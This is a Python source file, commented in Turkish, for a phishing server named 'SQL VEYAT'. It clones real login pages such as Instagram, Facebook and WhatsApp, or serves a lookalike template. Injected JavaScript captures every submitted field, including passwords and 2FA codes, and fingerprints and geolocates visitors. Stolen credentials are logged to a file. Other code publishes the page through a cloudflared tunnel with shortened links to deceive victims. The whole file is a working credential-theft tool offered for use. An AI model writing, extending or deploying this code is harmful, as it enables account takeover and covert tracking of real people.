#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL VEYAT — Phishing sunucusu v3
=============================================
İki mod:
  1. GÖMÜLÜ  — kendi HTML şablonumuz (SPA siteler için, çevrimdışı çalışır)
  2. KLON    — hedef sitenin GERÇEK login sayfası; kaynaklar mutlaklaştırılır,
               form bize yönlendirilir. Görünüm birebir orijinal olur.

Ziyaretçi bilgisi toplanır (IP, cihaz, ekran, GPU, dil, saat dilimi, konum).
Foto/video/ses izni İSTENMEZ — sayfa gerçekçi kalır.
"""

import argparse
import html
import json
import os
import re
import socket
import subprocess
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urljoin

try:
    import requests
except ImportError:
    requests = None

import phishing_sablon

LOG_DIR = os.path.join(os.path.expanduser("~"), ".config", "sql_veyat")
KAYIT_DOSYASI = os.path.join(LOG_DIR, "credentials.jsonl")
AYAR_DOSYASI = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".phishing_ayar.json")
KLON_DIZIN = os.path.join(LOG_DIR, "phishing_klon")  # V2.400.2: klon önbelleği
VARSAYILAN_PORT = 8080
UA = {"User-Agent": "Mozilla/5.0 (Linux; Android 16) SQLVEYAT/1.700"}

# V2.400.9: Instagram için hazır gerçek klon
IG_KLON_DOSYASI = os.path.join(os.path.dirname(os.path.abspath(__file__)), "instagram_gercek_klon.html")


def ayar_yukle():
    """Kayıtlı phishing özelleştirmelerini oku."""
    try:
        with open(AYAR_DOSYASI, encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def ayar_kaydet(ayar):
    try:
        with open(AYAR_DOSYASI, "w", encoding="utf-8") as f:
            json.dump(ayar, f, ensure_ascii=False, indent=2)
        return True
    except Exception:
        return False


# ═══════════════════════ V2.400.2: KLON ÖNBELLEK SİSTEMİ ═══════════════════════
def _klon_dosya_yolu(url):
    """URL'den güvenli dosya adı üret."""
    import hashlib
    # URL'yi hash'le — kısa, güvenli dosya adı
    hash_key = hashlib.md5(url.encode()).hexdigest()[:12]
    # URL'den marka adı çıkar (opsiyonel, okunabilirlik için)
    marka = url.split("/")[2].replace(".", "_")[:20] if "/" in url else "klon"
    return os.path.join(KLON_DIZIN, f"{marka}_{hash_key}.html")


def klon_onbellek_kaydet(url, sayfa):
    """Klon sayfasını diske kaydet."""
    try:
        os.makedirs(KLON_DIZIN, exist_ok=True)
        dosya = _klon_dosya_yolu(url)
        with open(dosya, "w", encoding="utf-8") as f:
            f.write(sayfa)
        return dosya
    except Exception:
        return None


def klon_onbellek_yukle(url):
    """Kayıtlı klon sayfasını oku. Yoksa None döner."""
    try:
        dosya = _klon_dosya_yolu(url)
        if os.path.exists(dosya):
            with open(dosya, encoding="utf-8") as f:
                return f.read()
    except Exception:
        pass
    return None


def klon_onbellek_sil(url):
    """Kayıtlı klonu sil (yeniden indirmek için)."""
    try:
        dosya = _klon_dosya_yolu(url)
        if os.path.exists(dosya):
            os.remove(dosya)
            return True
    except Exception:
        pass
    return False


def klon_onbellek_listesi():
    """Kayıtlı tüm klonları listele."""
    try:
        if not os.path.exists(KLON_DIZIN):
            return []
        return [f for f in os.listdir(KLON_DIZIN) if f.endswith(".html")]
    except Exception:
        return []

SAYFA = """<!DOCTYPE html>
<html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{marka} — Giriş</title>
<style>
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{font-family:-apple-system,Roboto,Arial,sans-serif;background:#fafafa;
       display:flex;align-items:center;justify-content:center;min-height:100vh}}
  .kutu{{background:#fff;border:1px solid #dbdbdb;border-radius:12px;padding:36px 32px;
        width:340px;text-align:center}}
  h1{{font-size:26px;margin-bottom:22px;color:#262626;font-weight:600}}
  input{{width:100%;padding:12px;margin-bottom:10px;border:1px solid #dbdbdb;
        border-radius:6px;font-size:14px;background:#fafafa}}
  button{{width:100%;padding:12px;background:#0095f6;color:#fff;border:0;
         border-radius:8px;font-size:15px;font-weight:600;cursor:pointer}}
  .alt{{font-size:12px;color:#8e8e8e;margin-top:18px}}
</style></head><body>
  <div class="kutu">
    <h1>{marka}</h1>
    <form method="POST" action="/giris">
      <input name="kullanici" placeholder="Kullanıcı adı, e-posta veya telefon" required>
      <input name="sifre" type="password" placeholder="Şifre" required>
      <button type="submit">Giriş Yap</button>
    </form>
    <div class="alt">© {marka}</div>
  </div></body></html>
"""

TESEKKUR = """<!DOCTYPE html><html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Yönlendiriliyor...</title>
<style>body{{font-family:-apple-system,Roboto,sans-serif;display:flex;flex-direction:column;
align-items:center;justify-content:center;height:100vh;color:#555;gap:14px}}
.sp{{width:34px;height:34px;border:3px solid #ddd;border-top-color:#0095f6;
border-radius:50%;animation:d .8s linear infinite}}@keyframes d{{to{{transform:rotate(360deg)}}}}
a{{color:#0095f6;text-decoration:none;font-weight:600}}</style></head>
<body><div class="sp"></div><p>Giriş başarılı, yönlendiriliyorsunuz...</p>
<a id="l" href="#">Devam etmek için dokunun</a>
<script>
var h={hedef};
document.getElementById('l').href=h;
setTimeout(function(){{location.replace(h);}},1200);
</script></body></html>
"""

TOPLAYICI_JS = """
<script>
(function(){
  function gonder(v){
    try{fetch('/_topla',{method:'POST',headers:{'Content-Type':'application/json'},
                        body:JSON.stringify(v)});}catch(e){}
  }
  var d = {ekran: screen.width+'x'+screen.height,
           pencere: innerWidth+'x'+innerHeight,
           dil: navigator.language, platform: navigator.platform,
           cekirdek: navigator.hardwareConcurrency || null,
           dokunmatik: ('ontouchstart' in window),
           tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
           ua: navigator.userAgent, referrer: document.referrer || null};
  try{
    var c=document.createElement('canvas');
    var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
    if(gl){var dbg=gl.getExtension('WEBGL_debug_renderer_info');
           if(dbg) d.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);}
  }catch(e){}
  gonder(d);
  // Konum: HTTPS (veya localhost) gerekir. HTTP'de tarayıcı izin vermez.
  // V1.800.0: HTTP'de GPS yoksa IP tabanlı konum yedeği devreye girer.
  var konum_alindi = false;
  if(navigator.geolocation){
    var denendi = false;
    function konumAl(){
      if(denendi) return; denendi = true;
      navigator.geolocation.getCurrentPosition(function(p){
        konum_alindi = true;
        gonder({konum:{lat:p.coords.latitude, lon:p.coords.longitude,
                       hassas:p.coords.accuracy, kaynak:'gps'}});
      }, function(e){
        gonder({konum_hata: (e && e.message) || 'izin yok',
                guvenli: !!window.isSecureContext});
        if(!konum_alindi) ipKonum();
      }, {timeout:12000, enableHighAccuracy:true, maximumAge:0});
    }
    konumAl();
    // Kullanıcı etkileşiminde tekrar dene (izin istemi için)
    document.addEventListener('click', konumAl, {once:true});
  } else {
    ipKonum();
  }

  // IP tabanlı konum (GPS yoksa / HTTP ise) — sunucu tarafında da denenir
  function ipKonum(){
    try{
      fetch('https://ipapi.co/json/', {mode:'cors'})
        .then(function(r){ return r.json(); })
        .then(function(j){
          if(j && j.latitude){
            gonder({konum:{lat:j.latitude, lon:j.longitude,
                           hassas:j.city ? 5000 : 20000, kaynak:'ip',
                           sehir:j.city, bolge:j.region, ulke:j.country_name,
                           isp:j.org}});
          }
        }).catch(function(){});
    }catch(e){}
  }
})();
</script>
"""


def yerel_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


def _kaydet(veri):
    os.makedirs(LOG_DIR, exist_ok=True)
    with open(KAYIT_DOSYASI, "a", encoding="utf-8") as f:
        f.write(json.dumps(veri, ensure_ascii=False) + "\n")


def _mutlaklastir(sayfa, taban):
    """Göreli kaynak yollarını (src/href) mutlak URL'ye çevir.

    <base> etiketi yerine bunu kullanıyoruz: <base> tarayıcıyı gerçek siteye
    yönlendirip formu bize döndürmüyordu.
    """
    def _degistir(m):
        etiket, ozn, tirnak, deger = m.group(1), m.group(2), m.group(3), m.group(4)
        if deger.startswith(("data:", "javascript:", "#", "mailto:", "tel:",
                             "http://", "https://", "//")):
            return m.group(0)
        return f"{etiket}{ozn}={tirnak}{urljoin(taban, deger)}{tirnak}"

    return re.sub(
        r'(<(?:link|script|img|source|iframe)\b[^>]*?\s)(src|href)=(["\'])([^"\']+)\3',
        _degistir, sayfa, flags=re.I)


def klon_al(url, onbellek_kullan=True):
    """Hedef login sayfasını çek; kaynakları mutlaklaştır, formu bize yönlendir.

    V2.400.2: Önbellek sistemi — ilk seferde indirir, diske kaydeder,
    sonraki seferlerde internete gitmez.

    V2.400.3: SPA siteleri de klonlanır — JavaScript API istekleri yakalanır.
    
    V2.400.9: Instagram için hazır gerçek klon kullanılır.
    """
    # V2.400.9: Instagram için hazır klonu kullan
    if "instagram.com" in url and os.path.exists(IG_KLON_DOSYASI):
        try:
            with open(IG_KLON_DOSYASI, encoding="utf-8") as f:
                return f.read()
        except Exception:
            pass
    
    # V2.400.2: Önbellekten yükle (varsa)
    if onbellek_kullan:
        onbellek = klon_onbellek_yukle(url)
        if onbellek:
            return onbellek

    if not requests:
        return None
    # V2.100.0: Instagram/Facebook/WhatsApp masaüstü UA'ya JS kabuğu veya
    # "tarayıcı desteklenmiyor" sayfası dönüyor. Mobil UA ile gerçek
    # <form>/<input> içeren login sayfası gelir.
    basliklar = dict(UA)
    basliklar["User-Agent"] = (
        "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36")
    basliklar["Accept-Language"] = "tr-TR,tr;q=0.9,en;q=0.8"
    # V2.400.0: Çoklu UA denemesi — farklı siteler farklı UA'lar için
    # farklı yanıtlar veriyor. Mobil UA bazı sitelerde 400 döndürüyor.
    ua_listesi = [
        # Mobil UA (Instagram, TikTok için iyi)
        ("Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
         "tr-TR,tr;q=0.9,en;q=0.8"),
        # Masaüstü UA (Facebook, WhatsApp için)
        ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
         "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7"),
    ]
    r = None
    for ua_str, lang in ua_listesi:
        basliklar = dict(UA)
        basliklar["User-Agent"] = ua_str
        basliklar["Accept-Language"] = lang
        basliklar["Accept"] = ("text/html,application/xhtml+xml,"
                               "application/xml;q=0.9,*/*;q=0.8")
        try:
            r = requests.get(url, headers=basliklar, timeout=15,
                             allow_redirects=True)
            # V2.400.0: 200 VEYA 400 (Facebook/WhatsApp 400 döner ama sayfa
            # kullanılabilir) — sadece 5xx (sunucu hatası) reddet
            if r.status_code < 500 and len(r.text) > 1000:
                break
        except Exception:
            continue
    if r is None or r.status_code >= 500 or len(r.text) < 1000:
        return None
    sayfa, taban = r.text, r.url

    # V2.400.3: SPA siteleri de klonlanır — JavaScript API istekleri yakalanır.
    # Eski SPA tespiti kaldırıldı; artık tüm siteler klonlanır.

    # V2.200.0: gerçek favicon'u yakala → sekme ikonu orijinal görünür
    m = re.search(r'<link[^>]+rel=["\'](?:shortcut )?icon["\'][^>]+href=["\']([^"\']+)',
                  sayfa, re.I)
    if m:
        Yakalayici.ayar.setdefault("favicon", urljoin(taban, m.group(1)))

    # V2.100.0: Varlık isteklerini orijinal siteye yönlendirmek için tabanı sakla
    Yakalayici.klon_taban = taban

    sayfa = re.sub(r"<base[^>]*>", "", sayfa, flags=re.I)
    sayfa = _mutlaklastir(sayfa, taban)

    # V2.400.6: SPA'lar için JavaScript'i temizle — sadece form yakalayıcı kalsın.
    # Instagram/WhatsApp gibi siteler JS ile form oluşturuyor ama API istekleri
    # yapıldığında hata veriyor. Çözüm: Harici JS'i kaldır, sadece inline script'ler kalsın.
    # Böylece sayfa görünür, form JS ile oluşur, ama API istekleri yapılmaz.

    # Harici script'leri kaldır (src= olan)
    sayfa = re.sub(r'<script\b[^>]*\bsrc\s*=\s*["\'][^"\']+["\'][^>]*>\s*</script>',
                   '', sayfa, flags=re.I)
    # Harici CSS'i kaldır (link rel=stylesheet)
    sayfa = re.sub(r'<link\b[^>]*\brel\s*=\s*["\']stylesheet["\'][^>]*>',
                   '', sayfa, flags=re.I)
    # Inline script'leri KORU (form oluşturma için gerekli olabilir)

    # V2.100.0: SPA'lar kök-uzunlukta mutlak yol kullanır (/static/...).
    # Bunlar bizde 404 oluyordu → mutlaklaştırıp orijinal siteye gönder.
    sayfa = re.sub(
        r'(<(?:link|script|img|source|iframe)\b[^>]*?\s)(src|href)=(["\'])/(?!/)([^"\']+)\3',
        lambda m: f"{m.group(1)}{m.group(2)}={m.group(3)}{urljoin(taban, '/' + m.group(4))}{m.group(3)}",
        sayfa, flags=re.I)

    sayfa = re.sub(r'(<form[^>]*?)\saction\s*=\s*["\'][^"\']*["\']',
                   r'\1 action="/giris"', sayfa, flags=re.I)
    sayfa = re.sub(r"<form(?![^>]*action)", '<form action="/giris"', sayfa, flags=re.I)
    sayfa = re.sub(r'(<form[^>]*?)\smethod\s*=\s*["\'][^"\']*["\']',
                   r'\1 method="post"', sayfa, flags=re.I)
    sayfa = re.sub(r'<input([^>]*type\s*=\s*["\']password["\'][^>]*)>',
                   lambda m: m.group(0) if "name=" in m.group(1)
                   else f'<input{m.group(1)} name="sifre">', sayfa, flags=re.I)

    # Form sonradan JS ile kurulabiliyor (Instagram) → MutationObserver + periyodik
    # V1.800.0-FIX: Instagram'da <form>/<input> HTML'de YOK, tamamı JS ile
    # kuruluyor. Bu yüzden: (a) form varsa action'ı bize çevir,
    # (b) her durumda submit/click yakala, alanları topla, bize gönder.
    zorla = """
<script>
(function(){
  function zorla(){
    document.querySelectorAll('form').forEach(function(f){
      if(f.getAttribute('action') !== '/giris'){
        f.setAttribute('action','/giris'); f.setAttribute('method','post');
      }
    });
    document.querySelectorAll('input[type=password]').forEach(function(i){
      if(!i.name) i.name='sifre';
    });
  }
  document.addEventListener('DOMContentLoaded', zorla);
  new MutationObserver(zorla).observe(document.documentElement,
    {childList:true, subtree:true});
  var n=0, t=setInterval(function(){ zorla(); if(++n>60) clearInterval(t); }, 250);

  // ── Her türlü giriş denemesini yakala ──
  var gonderildi = false;

  function alanlari_topla(){
    var d = {};
    document.querySelectorAll('input').forEach(function(i){
      var ad = i.name || i.getAttribute('aria-label') || i.type || '';
      if (i.type === 'password') ad = 'sifre';
      else if (/user|mail|tel|phone|login/i.test(ad)) ad = 'kullanici';
      if (ad && i.value) d[ad] = i.value;
    });
    return d;
  }

  function gonder(veri){
    if (gonderildi) return;
    gonderildi = true;
    try{
      fetch('/giris', {method:'POST',
        headers:{'Content-Type':'application/x-www-form-urlencoded'},
        body: new URLSearchParams(veri).toString(),
        keepalive: true});
    }catch(e){}
    setTimeout(function(){ location.href = '/_tesekkur'; }, 900);
  }

  // V2.100.0: Instagram 2 adımlı giriş — önce kullanıcı adı, sonra şifre.
  // İlk adımda şifre henüz yok; yine de kaydedilir, ikinci adımda tamamlanır.
  function gonder_ve_devam(veri){
    if (gonderildi) return;
    gonderildi = true;
    try{
      fetch('/giris', {method:'POST',
        headers:{'Content-Type':'application/x-www-form-urlencoded'},
        body: new URLSearchParams(veri).toString(),
        keepalive: true});
    }catch(e){}
    // Şifre de varsa bitir; yoksa sayfada kal (2. adım şifre ister)
    if (veri.sifre){
      setTimeout(function(){ location.href = '/_tesekkur'; }, 900);
    } else {
      setTimeout(function(){ gonderildi = false; }, 1500);
    }
  }

  // 1) Gerçek form submit — V2.100.0: sadece kullanıcı/şifre varsa durdur.
  // Instagram/Facebook'un JS'i formu kendisi gönderiyor; arama kutusu gibi
  // formlarda da yakalayıp sayfayı bozuyorduk.
  document.addEventListener('submit', function(ev){
    var d = alanlari_topla();
    if (d.kullanici || d.sifre){
      ev.preventDefault(); ev.stopPropagation();
      gonder_ve_devam(d);
    }
  }, true);

  // 2) JS ile çalışan butonlar (Instagram form kullanmıyor)
  document.addEventListener('click', function(ev){
    var b = ev.target.closest('button, div[role=button], span[role=button]');
    if (!b) return;
    var yazi = (b.innerText || '').toLowerCase();
    if (!/log ?in|giriş|sign ?in|devam|continue|next/.test(yazi)) return;
    var d = alanlari_topla();
    if (d.kullanici || d.sifre){
      setTimeout(function(){ gonder_ve_devam(d); }, 120);
    }
  }, true);

  // 3) Enter tuşu
  document.addEventListener('keydown', function(ev){
    if (ev.key !== 'Enter') return;
    var d = alanlari_topla();
    if (d.kullanici || d.sifre) setTimeout(function(){ gonder_ve_devam(d); }, 120);
  }, true);
})();
</script>
"""
    if re.search(r"</body>", sayfa, re.I):
        sayfa = re.sub(r"</body>", zorla + "</body>", sayfa, count=1, flags=re.I)
    else:
        sayfa += zorla

    # V2.400.2: Klonu diske kaydet (önbellek)
    if onbellek_kullan:
        klon_onbellek_kaydet(url, sayfa)

    return sayfa


def kisalt(url):
    """Gerçekçi görünen kısa link üret (is.gd → tinyurl yedek)."""
    if not requests:
        return url
    for servis in (f"https://is.gd/create.php?format=simple&url={url}",
                   f"https://tinyurl.com/api-create.php?url={url}"):
        try:
            r = requests.get(servis, headers=UA, timeout=8)
            if r.status_code == 200 and r.text.strip().startswith("http"):
                return r.text.strip()
        except Exception:
            continue
    return url


def tunel_baslat(port=VARSAYILAN_PORT, dogrula=True):
    """cloudflared varsa ücretsiz tünel aç → (url, proc). Yoksa None.

    V1.800.0-FIX: trycloudflare linkleri iki sebeple kırılıyordu:
      1) Tünel URL'si alınır alınmaz döndürülüyordu; Cloudflare DNS kaydı
         henüz yayılmamış oluyordu → tarayıcı NXDOMAIN / 1033 görüyordu.
         Artık URL herkese açık olarak 200 dönene kadar beklenir.
      2) cloudflared süreci ölünce (defunct) link 1033 veriyordu.
         Artık süreç canlı mı diye kontrol edilir, ölüyse None döner.
    """
    import shutil as _sh
    exe = _sh.which("cloudflared")
    if not exe:
        return None
    try:
        p = subprocess.Popen(
            [exe, "tunnel", "--url", f"http://127.0.0.1:{port}", "--no-autoupdate"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        url = None
        for _ in range(60):
            satir = p.stdout.readline()
            m = re.search(r"https://[-a-z0-9]+\.trycloudflare\.com", satir or "")
            if m:
                url = m.group(0)
                break
            if p.poll() is not None:
                return None
        if not url:
            try:
                p.terminate()
            except Exception:
                pass
            return None

        if dogrula:
            # DNS yayılımı + tünel sağlığı: 200 dönene kadar bekle (max ~40sn)
            for _ in range(20):
                if p.poll() is not None:
                    return None
                try:
                    r = requests.get(url, timeout=6, allow_redirects=True)
                    if r.status_code == 200:
                        return url, p
                except Exception:
                    pass
                time.sleep(2)
            # 200 gelmedi — yine de dene (bazı ağlarda yavaş yayılır)
            if p.poll() is not None:
                return None
        return url, p
    except Exception:
        return None


class Yakalayici(BaseHTTPRequestHandler):
    marka = "Giriş"
    yonlendirme = "https://example.com"
    klon = None
    klon_taban = ""      # varlık isteklerini orijinal siteye yönlendirmek için
    ayar = {}            # V2.200.0: kullanıcı phishing özelleştirmeleri
    yakalanan = []
    ziyaretler = []
    cihazlar = []
    olay = threading.Event()

    def log_message(self, *_):
        pass

    def _gonder(self, govde, kod=200, tip="text/html; charset=utf-8"):
        ham = govde.encode("utf-8") if isinstance(govde, str) else govde
        self.send_response(kod)
        self.send_header("Content-Type", tip)
        self.send_header("Content-Length", str(len(ham)))
        self.end_headers()
        self.wfile.write(ham)

    def _enjekte(self, sayfa):
        if re.search(r"</body>", sayfa, re.I):
            return re.sub(r"</body>", TOPLAYICI_JS + "</body>", sayfa, count=1, flags=re.I)
        return sayfa + TOPLAYICI_JS

    def _sayfa_istegi(self):
        """Bu istek bir HTML sayfası mı (klon verilecek), yoksa varlık/API mi?

        Tarayıcı gezinmesi `text/html` ister; fetch/XHR ve <script>/<img>
        istekleri JSON/JS/görsel ister. Varlık isteğine HTML dönmek SPA'yı
        bozuyordu.
        """
        kabul = self.headers.get("Accept", "")
        if "text/html" in kabul:
            return True
        if not kabul:  # eski tarayıcı/curl — gezinme say
            return True
        yol = self.path.split("?")[0].lower()
        return yol.endswith((".html", ".htm", "/"))

    def do_GET(self):
        # Teşekkür sayfası (JS yakalayıcı buraya yönlendirir)
        if self.path.startswith("/_tesekkur"):
            self._gonder(TESEKKUR.format(hedef=json.dumps(self.yonlendirme)))
            return
        if self.path.startswith("/_topla"):
            self._gonder("ok", tip="text/plain")
            return

        # V2.400.4: API/varlık istekleri — orijinal siteye 302 yerine boş JSON döndür.
        # Instagram/WhatsApp gibi SPA'lar /api/graphql, /ajax/... istekleri atar.
        # 302 ile orijinal siteye yönlendirmek tarayıcıda CORS hatası veriyordu.
        # Çözüm: API isteklerine boş/uygun response döndür, sayfa çalışsın.
        if self.klon and not self._sayfa_istegi():
            yol = self.path.split("?")[0].lower()
            # API/GraphQL istekleri → boş JSON
            if any(x in yol for x in ["/api/", "/ajax/", "/graphql", "/client_metrics"]):
                self._gonder("{}", tip="application/json")
                return
            # Diğer varlıklar (JS, CSS, img) → 204 No Content (boş)
            self.send_response(204)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return

        # Sayfa isteği: her yol aynı sayfayı verir (/accounts/login/, /login.php, / ...)
        kayit = {"tip": "ziyaret",
                 "zaman": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                 "ip": self.client_address[0], "yol": self.path,
                 "ua": self.headers.get("User-Agent", ""),
                 "referrer": self.headers.get("Referer", ""), "marka": self.marka}
        _kaydet(kayit)
        Yakalayici.ziyaretler.append(kayit)
        Yakalayici.olay.set()

        if self.klon:
            self._gonder(self._enjekte(self.klon))
        else:
            # V2.200.0: düz iskelet yerine markaya özel gerçekçi şablon
            self._gonder(self._enjekte(
                phishing_sablon.sayfa_uret(self.marka, Yakalayici.ayar)))

    def do_POST(self):
        uzunluk = int(self.headers.get("Content-Length", 0) or 0)
        govde = self.rfile.read(uzunluk).decode("utf-8", "replace")

        if self.path.startswith("/_topla"):
            try:
                veri = json.loads(govde)
            except Exception:
                veri = {}
            veri.update({"tip": "cihaz", "ip": self.client_address[0],
                         "zaman": datetime.now().strftime("%Y-%m-%d %H:%M:%S")})
            _kaydet(veri)
            Yakalayici.cihazlar.append(veri)
            Yakalayici.olay.set()
            self._gonder("ok", tip="text/plain")
            return

        alanlar = parse_qs(govde)

        def _bul(*adlar):
            for ad in adlar:
                for k, v in alanlar.items():
                    if ad in k.lower():
                        return v[0]
            return ""

        kullanici = _bul("user", "mail", "login", "phone", "tel",
                         "kullanici", "eposta", "email", "identifier",
                         "account", "name")
        sifre = _bul("pass", "sifre", "pwd", "parola", "secret")

        # Alan adı tanınmadıysa: sırayla dene (şifre = type=password olan)
        if not sifre:
            for k, v in alanlar.items():
                if "pass" in k.lower() or "sif" in k.lower():
                    sifre = v[0]
                    break
        if not sifre and len(alanlar) >= 2:
            # Bilinmeyen adlar: son alan genelde şifredir
            sifre = list(alanlar.values())[-1][0]
        if not kullanici and len(alanlar) >= 2:
            kullanici = list(alanlar.values())[0][0]

        # V1.800.0: SADECE kullanıcı/şifre değil — gönderilen HER alan saklanır.
        # Instagram/Facebook gibi siteler ek alanlar (2FA kodu, oturum, cihaz
        # kimliği, gizli input) yollar; hepsi ham olarak kaydedilir.
        tum_alanlar = {k: (v[0] if len(v) == 1 else v) for k, v in alanlar.items()}

        kayit = {"zaman": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                 "ip": self.client_address[0], "marka": self.marka,
                 "yol": self.path,
                 "ua": self.headers.get("User-Agent", ""),
                 "kullanici": kullanici, "sifre": sifre,
                 "alanlar": tum_alanlar,
                 "alan_sayisi": len(tum_alanlar),
                 "ham": govde[:4000]}
        _kaydet(kayit)
        Yakalayici.yakalanan.append(kayit)
        Yakalayici.olay.set()
        self._gonder(TESEKKUR.format(hedef=json.dumps(self.yonlendirme)))


def port_bos_mu(port):
    """Port dinlenebilir mi? (EADDRINUSE / izin hatalarını yakalar.)"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def bos_port(tercih=VARSAYILAN_PORT, deneme=20):
    """V2.100.0: `tercih` doluysa sıradaki boş portu döndür.

    Eskiden port sabitti (8080); önceki oturumdan kalan süreç veya başka bir
    uygulama portu tutunca "Address already in use" ile modül açılmıyordu.
    """
    if port_bos_mu(tercih):
        return tercih
    for p in range(tercih + 1, tercih + deneme + 1):
        if port_bos_mu(p):
            return p
    raise OSError(f"{tercih}-{tercih + deneme} aralığında boş port yok")


def baslat(marka, yonlendirme, port=VARSAYILAN_PORT, klon_url=None, ayar=None,
            onceden_klon=None):
    """Sunucuyu başlat. (sunucu, thread, url, klon_var) döndürür.

    Port doluysa otomatik boş port seçilir; gerçek port `sunucu.server_address`
    üzerinden okunur (çağıran taraf tüneli doğru porta bağlar).
    `ayar`: V2.200.0 kullanıcı özelleştirmeleri (başlık, buton, renk...).
    `onceden_klon`: V2.400.0 — önceden indirilmiş klon sayfası (tekrar indirme).
    """
    Yakalayici.marka = marka
    Yakalayici.yonlendirme = yonlendirme
    Yakalayici.ayar = dict(ayar or {})
    # V2.400.0: Önceden indirilmiş klon varsa onu kullan, yoksa indir
    if onceden_klon:
        Yakalayici.klon = onceden_klon
    elif klon_url:
        Yakalayici.klon = klon_al(klon_url)
    else:
        Yakalayici.klon = None
    try:
        sunucu = ThreadingHTTPServer(("0.0.0.0", port), Yakalayici)
    except OSError:
        sunucu = ThreadingHTTPServer(("0.0.0.0", bos_port(port)), Yakalayici)
    gercek_port = sunucu.server_address[1]
    th = threading.Thread(target=sunucu.serve_forever, daemon=True)
    th.start()
    return sunucu, th, f"http://{yerel_ip()}:{gercek_port}", bool(Yakalayici.klon)


def durdur(sunucu):
    try:
        sunucu.shutdown()
        sunucu.server_close()
    except Exception:
        pass


def main():
    ap = argparse.ArgumentParser(description="SQL VEYAT phishing sunucusu")
    ap.add_argument("--brand", default="Giriş")
    ap.add_argument("--redirect", default="https://example.com")
    ap.add_argument("--port", type=int, default=VARSAYILAN_PORT)
    ap.add_argument("--clone", help="klonlanacak gerçek login URL'si")
    a = ap.parse_args()

    sunucu, _, url, klon = baslat(a.brand, a.redirect, a.port, a.clone)
    print(f"Sunucu hazır: {url}  ({'KLON' if klon else 'GÖMÜLÜ'})")
    print("Ctrl+C ile durdur.\n")
    try:
        while True:
            if Yakalayici.olay.wait(timeout=1):
                Yakalayici.olay.clear()
                for k in Yakalayici.yakalanan:
                    print(f"[YAKALANDI] {k['zaman']} {k['ip']} {k['kullanici']} / {k['sifre']}")
                Yakalayici.yakalanan.clear()
    except KeyboardInterrupt:
        print("\nDurduruldu.")
    finally:
        durdur(sunucu)


if __name__ == "__main__":
    main()
